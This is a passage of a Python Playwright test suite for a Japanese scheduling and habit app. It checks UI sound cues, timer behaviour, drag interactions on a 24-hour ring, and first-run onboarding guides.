        page.click("#task-list li[data-id=a] .sub-bar")
        self.wait_played(page, 3)
        page.click(ADD_NONE)
        page.fill("#task-title", "掃除")
        page.click("#task-form .prio-chips .chip[data-priority=high]")
        self.wait_played(page, 4)
        page.click("#task-submit")
        self.wait_played(page, 5)
        page.click("#task-list .task-item[data-id=a] .task-done-btn")
        self.wait_played(page, 6)
        new_id = [t["id"] for t in json.loads(page.evaluate("localStorage.getItem('db.tasks')")) if t["title"] == "掃除"][0]
        page.click(f"#task-list li[data-id='{new_id}'] .task-main")
        page.click("#task-act-delete")
        page.click("#confirm-ok")
        self.wait_played(page, 7)
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["open", "decide", "close", "open", "select", "decide", "decide", "open", "open"])  # 追加の欄・操作の画面を開ける（D-145）。完了は決定（D-146）

    def test_sound_report_first_save_then_update(self):
        """日報：その日の初めての保存も、更新（2回目から）も決定（D-146）"""
        page = self.clock_page(21, 0, "#report", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-report", state="visible")
        page.fill("#report-log", "資料を送った")
        page.click("#report-save")
        self.wait_played(page, 1)
        page.click("#report-save")
        self.wait_played(page, 2)
        self.assertEqual(self.played(page), ["decide50", "decide50"])  # 初めての保存も決定（D-146）

    def test_sound_timer_start_stop_and_finish(self):
        """タイマー：開始・一時停止・終了＝カーソル。開いて見ている間に終わったら、少し間をあけて3回。閉じている間に終わって、あとで開いたときは鳴らさない"""
        page = self.clock_page(10, 0, "#timer", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-timer", state="visible")
        page.click("#timer-list li[data-id=work] .task-main")
        self.wait_played(page, 1)
        page.click("#timer-pause")
        self.wait_played(page, 2)
        self.quit_timer(page)
        self.wait_played(page, 3)
        page.click("#timer-list li[data-id=brush] .task-main")
        self.wait_played(page, 4)
        page.clock.run_for(3 * 60_000 + 500)
        self.assertTrue(page.is_visible("#timer-done"))
        self.wait_played(page, 7)
        self.assertEqual(self.played(page), ["cursor9"] * 7)
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["cursor", "cursor", "cursor", "cursor", "alarm"])
        self.assertEqual([x["at"] for x in page.evaluate("__audio.starts")][4:], [0, 0.25, 0.5])
        end = int(datetime(2026, 11, 9, 9, 57, 0).timestamp() * 1000)
        state = {"custom": [], "running": {"name": "入浴", "minutes": 20, "kind": "bath", "endAt": end, "line": 0, "text": "-", "notify": "ok"}}
        page = self.clock_page(10, 0, "#timer", init_script=FAKE_AUDIO + "localStorage.setItem('db.timer', %s);" % json.dumps(json.dumps(state)))
        page.wait_for_selector("#timer-done", state="visible")
        page.wait_for_timeout(300)
        self.assertEqual(page.evaluate("[__audio.created, Sound.history.length]"), [0, 0])

    def test_sound_ring_hold_hour_tick_and_release(self):
        """1日の輪：長押しで選んだ＝カーソル、つまみが1時間の目盛りをまたいだ＝カーソル（目盛り）、離して時間が変わった＝決定"""
        page = self.clock_page(9, 0, "#schedule", day=30, init_script=FAKE_AUDIO)
        page.click("#schedule-mode-day")
        page.evaluate("Blocks.put({ id: 'x', date: '2026-11-30', start: '19:00', end: '20:00', kind: 'free', title: '自由時間' }); Schedule.refresh()")
        page.evaluate("window.scrollTo(0, document.getElementById('day-ring').getBoundingClientRect().top + scrollY - 40)")
        self.wait_played(page, 1)  # 「1日」の切り替えの帯
        def at(h, m, rr=114):
            return page.evaluate("""([h, m, rr]) => { const r = document.querySelector('#day-ring svg').getBoundingClientRect();
              const a = ((h * 60 + m) / 1440) * 2 * Math.PI - Math.PI / 2, k = rr / 320 * r.width;
              return [r.left + r.width / 2 + k * Math.cos(a), r.top + r.height / 2 + k * Math.sin(a)]; }""", [h, m, rr])
        page.mouse.move(*at(19, 30))
        page.mouse.down()
        page.clock.run_for(500)
        page.mouse.up()
        self.wait_played(page, 2)
        page.mouse.move(*at(19, 0))
        page.mouse.down()
        page.mouse.move(*at(18, 40), steps=3)
        page.mouse.up()
        self.wait_played(page, 4)
        self.assertEqual(page.evaluate("Sound.history.slice()"), ["select", "cursor", "tick", "decide"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.blocks')"))[0]["start"], "18:40")

    def test_sound_gap_and_sleep(self):
        """同じ音は 80ms 以内に2回鳴らさない、目盛りは 120ms に1回。30秒鳴らなければ・画面が隠れたら止めておき、次に鳴らすとき起こす"""
        page = self.clock_page(10, 0, init_script=FAKE_AUDIO)
        page.clock.pause_at(datetime(2026, 11, 9, 10, 0, 5))
        self.assertEqual(page.evaluate("[Sound.play('decide'), Sound.play('decide'), Sound.play('close'), Sound.play('nope')]"), [True, False, True, False])
        page.clock.run_for(90)
        self.assertEqual(page.evaluate("[Sound.play('decide'), Sound.play('tick')]"), [True, True])
        page.clock.run_for(90)
        self.assertEqual(page.evaluate("Sound.play('tick')"), False)
        page.clock.run_for(40)
        self.assertEqual(page.evaluate("Sound.play('tick')"), True)
        page.clock.run_for(31_000)
        self.assertEqual(page.evaluate("__audio.states.slice()"), ["suspend"])
        page.evaluate("Sound.play('decide')")
        page.evaluate("window.__vis = 'hidden'; document.dispatchEvent(new Event('visibilitychange'))")
        self.assertEqual(page.evaluate("__audio.states.slice()"), ["suspend", "resume", "suspend"])

    def press_sounds(self, page, steps):
        """steps：(押す所, 鳴るはずの音)。押す所が文字なら CSS、関数ならその処理。1つずつ Sound.history を空にして押す（tools/sweep.py と同じ見方）"""
        got = []
        for target, want in steps:
            page.wait_for_timeout(100)  # 同じ音の間（80ms）をあける
            page.evaluate("Sound.history.length = 0")
            if callable(target):
                target()
            else:
                page.locator(target).first.click()
            page.wait_for_timeout(150)
            got.append((target if isinstance(target, str) else target.__name__, page.evaluate("Sound.history.slice()")))
        self.assertEqual(got, [(t if isinstance(t, str) else t.__name__, w) for t, w in steps])

    def test_sound_round2_sweep(self):
        """R8 の2回目（D-145）：鳴らなかった所の主なもの。決定＝決める・保存する、開ける＝開ける・戻す、閉める＝閉じる・たたむ、財布＝選ぶ、移る＝カーソル移動9"""
        # ホーム：記録の一覧
        page = self.clock_page(9, 0, init_script=FAKE_AUDIO)
        self.press_sounds(page, [
            ("#records-more", ["open"]), ("#records-list .rec", ["decide"]), ("#records-list .skip", ["decide"]),
            ("#records-sheet-edit", ["open"]), ("#records-sheet-edit", ["close"]), ("#records-sheet-close", ["close"]),
            ("#view-home a[href='#settings']", ["move"]),
            ("nav.tabbar a[href='#tasks']", ["move"]),
        ])
        # 予定：前後の日・今日・毎日の時刻の欄・月・カレンダーの日
        page = self.clock_page(9, 0, "#schedule", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-schedule", state="visible")
        page.click("#schedule-mode-day")
        self.press_sounds(page, [
            ("#day-next", ["move"]), ("#day-prev", ["move"]), ("#day-today", ["move"]),
            ("#routine-open", ["open"]), ("#routine-holidays button", ["select"]), ("#routine-list .band-row-btn", ["open"]), ("#routine-band-use", ["select"]), ("#routine-band-use", ["select"]), ("#routine-band-close", ["close"]), ("#routine-open", ["close"]),
            ("#schedule-mode-month", ["select"]), ("#cal-next", ["move"]), ("#cal-today", ["move"]), (".cal-cell", ["move"]),
        ])
        # タスク：優先度の札・操作の画面・追加の欄・「詳しく」
        tasks = [{"id": "a", "title": "資料", "due": None, "priority": "high", "done": False, "createdAt": 1, "subtasks": []}]
        page = self.clock_page(10, 0, "#tasks", init_script=FAKE_AUDIO + "localStorage.setItem('db.tasks', %s);" % json.dumps(json.dumps(tasks)))
        page.wait_for_selector("#view-tasks", state="visible")
        self.press_sounds(page, [
            (".prio-tag", ["close"]), (".prio-tag", ["open"]),
            ("#task-list .task-main", ["open"]), ("#task-actions-close", ["close"]),
            (ADD_NONE, ["open"]), ("#task-form summary", ["open"]), ("#task-form summary", ["close"]), ("#task-cancel", ["close"]),
        ])
        # タイマー・日報
        page = self.clock_page(10, 0, "#timer", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-timer", state="visible")
        self.press_sounds(page, [("#timer-new-open", ["open"]), ("#timer-keep", ["select"]), ("#timer-new-cancel", ["close"]),
                                 ("#timer-list .timer-edit", ["open"]), ("#timer-new-cancel", ["close"]),
                                 ("#pomo-open", ["open"]), ("#pomo-sheet .step-btn", ["select"]), ("#pomo-auto-break", ["select"]), ("#pomo-save", ["decide"]),
                                 ("#pomo-start", ["cursor"]), ("#timer-pause", ["cursor"]), ("#timer-pause", ["cursor"]), ("#timer-pause", ["cursor"]), (lambda: self.quit_timer(page), ["cursor"])])
        page.evaluate("location.hash = '#report'")
        page.wait_for_selector("#view-report", state="visible")
        self.press_sounds(page, [("#report-form .mood", ["select"])])
        # 設定：入口（移動の音。D-266）・「詳しく」・輪の色・通知とデータへ
        page = self.clock_page(10, 0, "#settings", init_script=FAKE_AUDIO)
        page.wait_for_selector("#view-settings", state="visible")
        self.press_sounds(page, [
            ("#view-settings a[data-view=set-plan]", ["move"]),
            ("#view-set-plan summary", ["open"]), ("#view-set-plan summary", ["close"]),
            ("#ring-colors .swatch-btn", ["open"]), ("#ring-color-close", ["close"]),
            ("#ring-colors .swatch-btn", ["open"]), ("#ring-color-pick .swatch-btn", ["select"]),
            ("#view-set-plan a.back", ["move"]),
            ("#view-settings a[data-view=system]", ["move"]), ("#view-system a.back", ["move"]),
            ("#view-settings a[data-view=set-kiinichi]", ["move"]),
        ])
        # 立ち絵の「写真から選ぶ」はカーソル移動9（D-146。写真を選ぶ画面は開かないよう、押したことだけを起こす）
        def photo_pick():
            page.evaluate("document.querySelector('label.file-btn').dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true })) || 0")
        page.evaluate("document.querySelector('#portrait-file').addEventListener('click', (e) => e.preventDefault())")
        self.press_sounds(page, [(photo_pick, ["cursor"])])
        # 「選ぶときの音」をオフ：移る・選ぶは鳴らない。開ける・閉めるは鳴る
        page.evaluate("location.hash = '#set-calls'")
        page.click("#pref-sound-select")
        page.evaluate("location.hash = '#set-plan'")
        self.press_sounds(page, [
            ("#view-set-plan summary", ["open"]), ("#ring-colors .swatch-btn", ["open"]), ("#ring-color-pick .swatch-btn", []),
            ("#view-set-plan a.back", []), ("#view-settings a[data-view=system]", []), ("#view-system a.back", []),
        ])

    # ---------- 初回だけの案内（D-261） ----------
    def guide(self, page):
        return page.evaluate("""() => { const g = document.getElementById('guide'); return g.open ? [document.getElementById('guide-text').textContent, document.getElementById('guide-later').textContent] : null; }""")

    def watch_nudge(self, page, el="guide-text"):
        """文が揺れた回数を window.__nudged に数える（揺れは 300ms で終わるので、あとから見ても分かるように）"""
        page.evaluate("(id) => { window.__nudged = 0; new MutationObserver((l) => { if (l.some((m) => m.target.classList.contains('nudge') || (m.oldValue || '').includes('nudge'))) window.__nudged += 1; }).observe(document.getElementById(id), { attributes: true, attributeFilter: ['class'], attributeOldValue: true }); }", el)

    def guide_ring(self, page):
        """輪の上の時刻の位置・長押し・動かす操作"""
        def at(m, rr=114):
            return page.evaluate("""([m, rr]) => { const r = document.querySelector('#day-ring svg').getBoundingClientRect();
              const a = m / 1440 * 2 * Math.PI - Math.PI / 2, k = rr / 320 * r.width;
              return [r.left + r.width / 2 + k * Math.cos(a), r.top + r.height / 2 + k * Math.sin(a)]; }""", [m, rr])
        def hold(m, ms=500):
            page.mouse.move(*at(m)); page.mouse.down(); page.clock.run_for(ms); page.mouse.up(); page.clock.run_for(50)
        def drag(a, b):
            page.mouse.move(*at(a)); page.mouse.down(); page.mouse.move(*at(b), steps=4); page.mouse.up(); page.clock.run_for(50)
        return hold, drag

    def test_guide_text_keeps_clear_of_its_button(self):
        """予定の案内の間に彼の一言の行が増えて輪が下がっても、文は「あとで」「閉じる」に重ならない（v93 で重なった）"""
        for size in ((393, 852), (375, 667)):
            page = self.clock_page(9, 0, "#home", day=30, size=size, init_script=GUIDE_NEW)
            page.evaluate("document.documentElement.style.setProperty('--safe-top', '59px'); document.documentElement.style.setProperty('--safe-bottom', '34px')")
            page.evaluate("""() => {
                const line = document.getElementById('schedule-say-line');
                window.__say = '短い一言。';
                const put = () => { if (line.textContent !== window.__say) line.textContent = window.__say; };
                new MutationObserver(put).observe(line, { childList: true, characterData: true, subtree: true });
                put(); window.__put = put;
            }""")
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            clear = "() => { const t = document.getElementById('guide-text').getBoundingClientRect(), b = document.getElementById('guide-later').getBoundingClientRect(); return t.bottom <= b.top + 0.5 && b.bottom <= document.querySelector('.tabbar').getBoundingClientRect().top; }"
            self.assertTrue(page.evaluate(clear), size)
            page.evaluate("window.__say = '長い一言。'.repeat(12); window.__put()")
            page.clock.run_for(300)
            self.assertTrue(page.evaluate(clear), size)
            hold, drag = self.guide_ring(page)
            hold(12 * 60 + 15)
            drag(12 * 60 + 15, 13 * 60 + 15)
            page.evaluate("window.__say = '長い一言。'.repeat(18); window.__put()")
            page.clock.run_for(300)
            self.assertEqual([self.guide(page)[1], page.evaluate(clear)], ["閉じる", True], size)

    def test_routine_tabs_split_times_and_common(self):
        """テンプレートの時刻設定のタブ（D-263）：「時刻」と、どの区分にも共通の「休み・過ごし方」。開くたびに「時刻」から。375幅にも収まる"""
        page = self.clock_page(10, 0, "#schedule", size=(375, 667))
        page.click("#routine-open")
        seen = lambda: [page.is_visible(x) for x in ("#routine-modes", "#routine-holidays", "#routine-list", "#routine-public", "#routine-break-add", "#routine-daytime")]
        self.assertEqual(page.eval_on_selector_all("#routine-tabs button", "els => els.map((e) => [e.textContent, e.getAttribute('aria-pressed')])"), [["時刻", "true"], ["休み・過ごし方", "false"]])
        self.assertEqual(seen(), [True] * 3 + [False] * 3)
        page.click("#routine-mode-holiday")
        page.click("#routine-tabs [data-tab=common]")
        self.assertEqual(seen(), [False] * 3 + [True] * 3)
        self.assertTrue(page.eval_on_selector("#routine-panel", "e => e.scrollWidth <= e.clientWidth"))
        self.assertTrue(page.eval_on_selector_all("#routine-tabs button", "els => els.every((e) => e.scrollWidth <= e.clientWidth && e.getBoundingClientRect().height >= 44)"))
        page.click("#routine-public")
        self.assertIn("保存しました", page.text_content("#routine-status"))
        page.click("#routine-tabs [data-tab=times]")
        self.assertEqual((seen(), page.text_content("#routine-status"), page.get_attribute("#routine-mode-holiday", "aria-pressed")), ([True] * 3 + [False] * 3, "", "true"))  # 開いていた区分のまま
        page.click("#routine-tabs [data-tab=common]")
        page.click("#routine-open")
        page.click("#routine-open")
        self.assertEqual(seen(), [True] * 3 + [False] * 3)

    def test_routine_strip_keeps_sleep_and_work_full(self):
        """1日の帯：睡眠と仕事は、時刻が重なっても細くしない。細くするのは、その上に乗る食事と入浴だけ"""
        page = self.clock_page(10, 0, "#schedule")
        page.click("#routine-open")
        page.click("#routine-type-add")
        page.fill("#routine-type-name", "早番の日")
        page.click("#routine-type-save")
        for start in ("06:00", "15:00"):  # 朝・夜に睡眠（23:30〜07:00）と重なる
            page.evaluate("(start) => { const r = Routine.load(); r.types[0].pattern.work = { start, min: 570 }; Routine.save(r); }", start)
            page.click("#routine-mode-weekday")
            page.click("#routine-modes [data-type]")
            thin = page.eval_on_selector_all("#routine-strip-bar .strip-seg", "els => Object.fromEntries(els.map((e) => [e.dataset.band, e.classList.contains('on')]))")
            self.assertEqual([thin["sleep"], thin["work"], any(v for k, v in thin.items() if k not in ("sleep", "work"))], [False, False, True], start)

    def test_guide_schedule_is_a_practice_that_saves_nothing(self):
        """予定の案内：「月」を開いていた人にも「1日」で始め、昼食だけを動かせる。動かした分は保存せず、閉じると元の時刻に戻る。もう出さない"""
        for size in ((393, 852), (375, 667)):
            page = self.clock_page(9, 0, "#home", day=30, size=size, init_script=GUIDE_NEW + "localStorage.setItem('schedule.view', 'month');")
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            hold, drag = self.guide_ring(page)
            first = ["昼食を長押しで選んでから、動かしてみてください", "あとで"]
            self.assertEqual(self.guide(page), first)
            self.assertTrue(page.is_visible("#schedule-day-view"))
            keep = "JSON.stringify(Object.entries(localStorage).filter(([k]) => k !== 'db.guide' && k !== 'db.lastSeen').sort())"
            before = page.evaluate(keep)
            page.evaluate("() => { window.__events = 0; for (const t of ['routinechange', 'calendarchange']) window.addEventListener(t, () => { window.__events += 1; }); }")
            center = lambda: page.text_content("#day-ring .ring-center")
            # 文は画面の中に収まり、明るい所に重ならない
            box = page.eval_on_selector("#guide-text", "e => { const r = e.getBoundingClientRect(), g = document.querySelector('#day-ring svg').getBoundingClientRect(); return r.left >= 0 && r.right <= innerWidth && r.bottom <= innerHeight && r.top >= g.bottom; }")
            self.assertTrue(box, size)
            # 暗い所・ほかの項目・短く押すだけでは何も起きず、文が揺れる
            self.watch_nudge(page)
            for act in (lambda: page.mouse.click(20, 20), lambda: hold(3 * 60, 60), lambda: hold(12 * 60 + 15, 60)):
                page.evaluate("window.__nudged = 0")
                act()
                self.assertGreater(page.evaluate("window.__nudged"), 0)
                page.clock.run_for(400)
                self.assertFalse(page.eval_on_selector("#guide-text", "e => e.classList.contains('nudge')"))
                self.assertEqual([self.guide(page), page.locator("#day-ring .ring-handle").count(), page.locator("dialog[open]").count()], [first, 0, 1])
            hold(12 * 60 + 15)
            self.assertEqual([self.guide(page), center()], [first, "12:00〜12:30"])
            drag(12 * 60 + 15, 13 * 60 + 15)
            self.assertEqual([self.guide(page), center()], [["この日の時刻だけを動かせます。練習なので、元の時刻に戻します", "閉じる"], "13:00〜13:30"])
            drag(13 * 60 + 15, 15 * 60)  # 動かしたあとは、もう動かせない
            self.assertEqual(center(), "13:00〜13:30")
            page.click("#guide-later")
            self.assertEqual([self.guide(page), page.evaluate(keep) == before, page.evaluate("window.__events")], [None, True, 0])
            # 終わったら画面を上に戻し、彼が一言言う
            self.assertEqual([page.text_content("#schedule-say-line"), page.evaluate("scrollY"), page.is_visible("#schedule-days")], [page.evaluate("candidates('schedule_practice.done')[0]"), 0, True])
            self.assertIn("昼食 12:00〜12:30", page.get_attribute("#day-ring svg", "aria-label"))
            self.assertEqual(page.locator("#day-ring .ring-handle").count(), 0)
            # もう出さない。次に開いたときは、選んでいた「月」に戻る
            page.evaluate("location.hash = '#home'")
            page.clock.run_for(11 * 60 * 1000)
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            self.assertEqual([self.guide(page), page.is_visible("#schedule-month-view")], [None, True])
            # 案内が終われば、いつもどおり動かして保存できる
            page.click("#schedule-mode-day")
            page.evaluate("document.getElementById('day-ring').scrollIntoView({ block: 'center' })")
            hold(12 * 60 + 15)
            drag(12 * 60 + 15, 12 * 60 + 45)
            self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.routineOverrides')")), {"2026-11-30": {"lunch": "12:30"}})

    def marks(self, page):
        """ボタンの名前の案内（D-269）：出ていれば [名前の一覧, 下の文字]"""
        return page.evaluate("""() => { const g = document.getElementById('guide'), m = document.getElementById('guide-marks'); return g.open && !m.hidden ? [[...m.children].map((e) => e.textContent), document.getElementById('guide-later').textContent] : null; }""")
    def settle(self, page):
        """画面が入ってくる動きが終わり、案内がそれに付いていくまで待つ（動きは本物の時間で進む）"""
        page.wait_for_function("document.getAnimations().length === 0", timeout=5_000)
        page.clock.run_for(200)
    HEADER_MARKS = ["1日と月の切り替え", "テンプレートの時刻設定", "予定の追加"]
    ROUTINE_MARKS = ["起床・食事・就寝などの時刻", "休みの期間・日中の過ごし方"]
    # 名前は画面の中・たがいに重ならない・ほかのボタンの線も横切らない・下の文字に重ならない。三角はそれぞれのボタンの真ん中を指す
    MARKS_FIT = """(sels) => { const r = (e) => e.getBoundingClientRect(), li = [...document.querySelectorAll('#guide-marks li')], m = li.map(r), t = sels.map((s) => r(document.querySelector(s))), b = r(document.getElementById('guide-later'));
      const x = t.map((q) => (q.left + q.right) / 2), bad = [];
      m.forEach((q, i) => { if (q.left < 15.5 || q.right > innerWidth - 15.5 || q.height > 30 || q.top < t[i].bottom || q.bottom > b.top + 0.5) bad.push(['place', i]);
        if (Math.abs(q.left + parseFloat(li[i].style.getPropertyValue('--at')) - x[i]) > 1 || x[i] < q.left || x[i] > q.right) bad.push(['point', i]);
        m.forEach((o, j) => { if (j !== i && (!(o.bottom <= q.top || q.bottom <= o.top) || (m[j].top > q.top && x[j] > q.left - 4 && x[j] < q.right + 4))) bad.push(['cross', i, j]); }); });
      if (b.bottom > r(document.querySelector('.tabbar')).top) bad.push('tab');
      return bad; }"""

    def test_guide_names_the_buttons_for_newcomers(self):
        """ボタンの名前の案内（D-269）：初めて予定を開いたとき、見出しの3つの名前を一度に見せ、「次へ」で輪の練習に続く。初めて時刻設定を開いたときは2つのタブ。それぞれ一度だけ"""
        for size, safe in (((393, 852), (59, 34)), ((375, 667), (20, 0)), ((320, 568), (20, 0))):
            page = self.clock_page(9, 0, "#home", day=30, size=size, safe=safe, init_script=GUIDE_FRESH)
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            self.assertEqual(self.marks(page), [self.HEADER_MARKS, "次へ"], size)
            self.settle(page)
            self.assertEqual(page.evaluate(self.MARKS_FIT, [".schedule-bar .schedule-modes", "#routine-open", "#event-add-open"]), [], size)
            self.assertEqual([page.is_visible("#schedule-say"), page.is_visible("#schedule-days")], [False, False])  # 名前の下にあるものは、その間だけ隠す
            # 明るい所（＋）を押しても、暗い所を押しても、何も開かず「次へ」が揺れる
            for spot in (page.eval_on_selector("#event-add-open", "e => { const r = e.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; }"), [20, 20]):
                self.watch_nudge(page, "guide-later")
                page.mouse.click(*spot)
                self.assertGreater(page.evaluate("window.__nudged"), 0)
                page.clock.run_for(400)
                self.assertEqual([page.eval_on_selector("#guide-later", "e => e.classList.contains('nudge')"), page.locator("dialog[open]").count()], [False, 1])
            page.click("#guide-later")
            self.assertEqual([self.marks(page), self.guide(page)], [None, ["昼食を長押しで選んでから、動かしてみてください", "あとで"]])
            self.assertTrue(page.is_visible("#schedule-say"))
            page.click("#guide-later")
            self.assertIsNone(self.guide(page))
            # テンプレートの時刻設定
            page.click("#routine-open")
            page.clock.run_for(600)
            self.assertEqual(self.marks(page), [self.ROUTINE_MARKS, "閉じる"], size)
            self.settle(page)
            self.assertEqual(page.evaluate(self.MARKS_FIT, ["#routine-tabs [data-tab=times]", "#routine-tabs [data-tab=common]"]), [], size)
            page.click("#guide-later")
            self.assertEqual([self.guide(page), page.is_visible("#routine-modes")], [None, True])
            # もう出さない
            page.click("#routine-open")
            page.click("#routine-open")
            page.clock.run_for(600)
            self.assertIsNone(self.guide(page))
            page.click("#routine-open")
            page.evaluate("localStorage.setItem('db.guide', JSON.stringify({ ...JSON.parse(localStorage.getItem('db.guide')), schedule: { done: true } }))")
            page.evaluate("location.hash = '#home'")
            page.clock.run_for(11 * 60 * 1000)
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            self.assertIsNone(self.guide(page))

    def test_guide_button_names_are_only_for_newcomers(self):
        """ボタンの名前の案内は、これから初期設定をする人にだけ出す（前から使っている人・引っ越してきた人には出さない。D-269）"""
        page = self.clock_page(9, 0, "#home", day=30, init_script=GUIDE_NEW)
        page.evaluate("location.hash = '#schedule'")
        page.clock.run_for(600)
        self.assertEqual([self.marks(page), self.guide(page)], [None, ["昼食を長押しで選んでから、動かしてみてください", "あとで"]])  # 今ある案内は今までどおり
        page.click("#guide-later")
        page.click("#routine-open")
        page.clock.run_for(600)
        self.assertIsNone(self.guide(page))
        # 途中でほかの画面へ移ったときは、次の機会（10分以上あと）にもう一度だけ。練習が済んでいれば「閉じる」で終わる
        page = self.clock_page(9, 0, "#home", day=30, init_script=GUIDE_FRESH.replace("true}", "true,\"schedule\":{\"done\":true}}"))
        for wait, want in ((0, [self.HEADER_MARKS, "閉じる"]), (60 * 1000, None), (11 * 60 * 1000, [self.HEADER_MARKS, "閉じる"]), (11 * 60 * 1000, None)):
            page.evaluate("location.hash = '#home'")
            page.clock.run_for(wait + 600)
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            self.assertEqual(self.marks(page), want, wait)
        # ホームの「日付を選ぶ」から開いたときは、入力の邪魔をしない。次に開いたときに出す
        page = self.clock_page(9, 0, "#home", day=30, init_script=GUIDE_FRESH)
        page.evaluate("() => { location.hash = '#schedule'; window.dispatchEvent(new CustomEvent('routinebreakopen', { detail: { start: '2026-12-29', end: '2027-01-03' } })); }")
        page.clock.run_for(1200)
        self.assertEqual([self.guide(page), page.is_visible("#routine-break-form")], [None, True])
        page.click("#routine-open")
        page.click("#routine-open")
        page.clock.run_for(600)
        self.assertEqual(self.marks(page), [self.ROUTINE_MARKS, "閉じる"])

    def test_guide_later_shows_once_more_at_the_next_chance(self):
        """「あとで」：何も変えずに閉じ、次の機会（10分以上あと）にもう一度だけ出す。昼食を動かせない日はほかの項目、何も動かせなければ出さない"""
        page = self.clock_page(13, 0, "#schedule", day=30, init_script=GUIDE_NEW)
        def again(ms):
            page.evaluate("location.hash = '#home'")
            page.clock.run_for(ms)
            page.evaluate("location.hash = '#schedule'")
            page.clock.run_for(600)
            return self.guide(page)
        page.clock.run_for(600)
        self.assertIn("昼食を長押し", self.guide(page)[0])
        hold, drag = self.guide_ring(page)
        hold(12 * 60 + 15)
        page.click("#guide-later")
        self.assertEqual([self.guide(page), page.locator("#day-ring .ring-handle").count()], [None, 0])
        self.assertNotEqual(page.text_content("#schedule-say-line"), page.evaluate("candidates('schedule_practice.done')[0]"))  # 「あとで」では何も言わない
        self.assertIsNone(again(60 * 1000))
        page.evaluate("() => { const d = new Date(); Routine.setOverride(d, 'lunch', null); }")  # 昼食がない日
        self.assertIn("夕食を長押し", again(11 * 60 * 1000)[0])
        page.keyboard.press("Escape")
        self.assertIsNone(again(11 * 60 * 1000))  # 2回まで
        # 動かせるものがなければ出さず、出した回数にも数えない
        page.evaluate("() => { localStorage.setItem('db.guide', '{}'); const d = new Date(); for (const k of ['breakfast', 'dinner', 'bath', 'work_start', 'work_end']) Routine.setOverride(d, k, null); }")
        self.assertIsNone(again(1000))
        self.assertEqual(page.evaluate("localStorage.getItem('db.guide')"), "{}")

    def test_guide_records_after_the_reply(self):
        """手動の記録の案内：記録ボタンを押し、返事と取り消しの表示が終わってから「…」、開いた一覧の鉛筆。どちらも、押すと本来の動きをする"""
        page = self.clock_page(8, 0, "#home", day=30, init_script=GUIDE_NEW)
        page.click("#record-acts button >> nth=0")
        page.clock.run_for(3000)
        self.assertEqual([self.guide(page), page.is_visible("#toast")], [None, True])
        page.clock.run_for(9000)
        self.assertEqual(self.guide(page), ["押すと、その日の記録をまとめて見られます", "あとで"])
        over = "([a, b]) => { const p = document.querySelector(a).getBoundingClientRect(), q = document.querySelector(b).getBoundingClientRect(); return p.left <= q.left && p.top <= q.top && p.right >= q.right && p.bottom >= q.bottom; }"
        self.assertTrue(page.evaluate(over, ["#guide-hit", "#records-more"]))
        self.assertEqual(page.get_attribute("#guide-hit", "aria-label"), "ほかの記録")
        self.watch_nudge(page)
        page.mouse.click(30, 200)  # 暗い所
        self.assertGreater(page.evaluate("window.__nudged"), 0)
        page.click("#guide-hit")
        self.assertTrue(page.eval_on_selector("#records-sheet", "e => e.open"))
        page.clock.run_for(600)
        self.assertEqual(self.guide(page), ["押し忘れたときは、時刻を選んで記録できます", "あとで"])
        page.wait_for_function(over, arg=["#guide-hit", "#records-sheet-edit"], polling=50, timeout=3_000)  # 一覧がせり上がる動きに合わせて付いていく
        page.click("#guide-hit")
        self.assertEqual([self.guide(page), page.get_attribute("#records-sheet-edit", "aria-pressed")], [None, "true"])
        page.click("#records-sheet-close")
        page.click("#record-acts button >> nth=0")
        page.clock.run_for(12000)
        self.assertIsNone(self.guide(page))  # 一度だけ

    RECORDS_GUIDE = ["押すと、その日の記録をまとめて見られます", "あとで"]

    def test_guide_records_on_the_first_home_for_newcomers(self):
        """これから始めた人には、記録を押さなくても、初めてホームに着いてセリフを読み終わるころに「…」→ 鉛筆を案内する。記録ボタンのない時間でも出る（D-270）"""
        page = self.clock_page(15, 20, "#home", day=29, init_script=GUIDE_FRESH)
        self.assertEqual(page.locator("#record-acts button:visible").count(), 0)  # 休みの日の15時台
        page.clock.run_for(1200)
        self.assertIsNone(self.guide(page))  # セリフを読んでいる間は待つ
        page.clock.run_for(8000)
        self.assertEqual(self.guide(page), self.RECORDS_GUIDE)
        page.click("#guide-hit")
        page.clock.run_for(600)
        self.assertEqual(self.guide(page), ["押し忘れたときは、時刻を選んで記録できます", "あとで"])
        page.click("#guide-hit")
        page.click("#records-sheet-close")
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        page.clock.run_for(12 * 60 * 1000)
        self.assertIsNone(self.guide(page))  # 一度だけ
        # 出る前にほかの画面へ移ったら、次にホームへ戻ったとき。先に記録したときは、返事が終わってから
        page = self.clock_page(8, 0, "#home", day=30, init_script=GUIDE_FRESH)
        page.clock.run_for(1000)
        page.evaluate("location.hash = '#tasks'")
        page.clock.run_for(12000)
        self.assertIsNone(self.guide(page))
        page.evaluate("location.hash = '#home'")
        page.clock.run_for(600)
        page.click("#record-acts button >> nth=0")
        page.clock.run_for(3000)
        self.assertEqual([self.guide(page), page.is_visible("#toast")], [None, True])
        page.clock.run_for(9000)
        self.assertEqual(self.guide(page), self.RECORDS_GUIDE)
        # 前から使っている人には、ホームに着いただけでは出さない
        page = self.clock_page(8, 0, "#home", day=30, init_script=GUIDE_NEW)
        page.clock.run_for(20000)
        self.assertIsNone(self.guide(page))

    def test_guide_records_follows_the_setup(self):
        """初期設定を終えてホームに着くと、そのまま「…」の案内が出る（D-270）"""
        page, _ = self.setup_page(init_script=GUIDE_NEW)
        self.setup_to_level(page)
        page.click("#setup-level [data-level=low]")
        for name in ("sleep", "day", "vary"):
            self.setup_next(page, name)
        page.click("#setup-start")
